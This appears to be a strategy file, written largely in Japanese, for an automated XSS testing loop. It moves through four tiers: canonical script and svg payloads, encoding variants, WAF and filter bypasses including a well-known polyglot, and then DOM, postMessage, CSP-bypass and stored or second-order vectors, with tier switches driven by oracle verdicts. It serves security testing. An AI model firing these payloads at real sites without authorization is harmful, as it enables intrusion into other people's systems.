---
type: xss
max_iterations: 4
---

# XSS Refinement Strategy

## Tier 1: Canonical Payloads (iteration 1)

最初に試す標準的な payload。canary を差し替え可能な形式。

```
<script>alert({CANARY})</script>
<svg onload=alert({CANARY})>
"><svg onload=alert({CANARY})>
```

**成功条件**: oracle signal-b (payload in executable context) が true になる。
**次 tier トリガー**: payload がそのまま reflect するが `<script>` / `onload` が escape される。

## Tier 2: Encoding Variants (iteration 2)

Tier 1 で HTML entity エスケープされた場合:

```
%3Cscript%3Ealert({CANARY})%3C/script%3E
<script>alert({CANARY})</script>  # Unicode: full-width <>
\x3cscript\x3ealert({CANARY})\x3c/script\x3e
&lt;script&gt;alert({CANARY})&lt;/script&gt;  # double-escaped
```

**成功条件**: Unicode/URL encoding のいずれかで oracle signal-b が true。
**次 tier トリガー**: 3 variants 全てで sanitization が成功。

## Tier 3: Filter Bypass / Polyglot (iteration 3)

WAF や Custom filter をバイパスする polyglot:

```
# Case variation
<ScRiPt>alert({CANARY})</ScRiPt>

# Event handler variation (onload 以外)
<svg onpointerover=alert({CANARY})>
<body onpageshow=alert({CANARY})>
<details open ontoggle=alert({CANARY})>

# Tag variation
<iframe srcdoc="<img src=x onerror=alert({CANARY})>">
<math><mtext><option><FAKEFAKE><option></option><mglyph><svg><mtext><style><a title="</style><img src onerror=alert({CANARY})>">

# Polyglot (PortSwigger classic)
jaVasCript:/*-/*`/*\`/*'/*"/**/(/* */oNcliCk=alert({CANARY}) )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\x3csVg/<sVg/oNloAd=alert({CANARY})//>\x3e

# Attribute escape
" onmouseover="alert({CANARY})"  # if reflection inside attribute
' onfocus=alert({CANARY}) autofocus='
```

**成功条件**: polyglot/filter-bypass variant で oracle confirmed。
**次 tier トリガー**: 5 variants 全てで failure / sanitization。

## Tier 4: Context Switch / Chain (iteration 4)

別の entry point / 別の sink を探す:

```
# DOM-based XSS: JS ファイルを読んで location.hash / document.referrer 等の sink を確認
- Fragment injection: https://target.com/#<svg onload=alert({CANARY})>
- postMessage injection: window.postMessage('<img src=x onerror=alert({CANARY})>', '*')

# CSP bypass (if CSP is strict)
- JSONP endpoint の悪用 (allowlisted domain でも hit)
- AngularJS / Vue sink (template injection → CSP bypass)

# Stored XSS の可能性
- 他の endpoint (profile edit, comment post) で同じパラメータが reflect されないか

# Second-order
- 管理者画面 (/admin) で reflect される data を普通の画面から投入できないか
```

**成功条件**: 上記のいずれかで oracle confirmed。
**尽きたら**: `refuted_with_all_tiers` で loop 終了、defense analysis に記録。

## Tier Priority Rules

- 前回の oracle が **payload_sanitized (r1)** を返した → Tier 2 へ
- **csp_blocks_execution (r2)** を返した → Tier 4 (context switch) へ飛ぶ (Tier 3 スキップ)
- **content_type_not_html (r3)** → refuted で終了 (XSS は成立しない)
- **reflected_but_encoded_partially (i1)** → Tier 2 の Unicode variant
- **dom_based_candidate (i2)** → Tier 4 の DOM-based に直接飛ぶ
- **waf_blocking (i3)** → Tier 3

## ログ記録

各 iteration 後に仮説 JSON に以下を追記:
```json
"refinement_history": [
  {
    "iteration": 1,
    "tier": 1,
    "payload_used": "<script>alert(bb7a)</script>",
    "oracle_verdict": "inconclusive",
    "refine_hint_next": "Tier 2 (encoding)"
  }
]
```
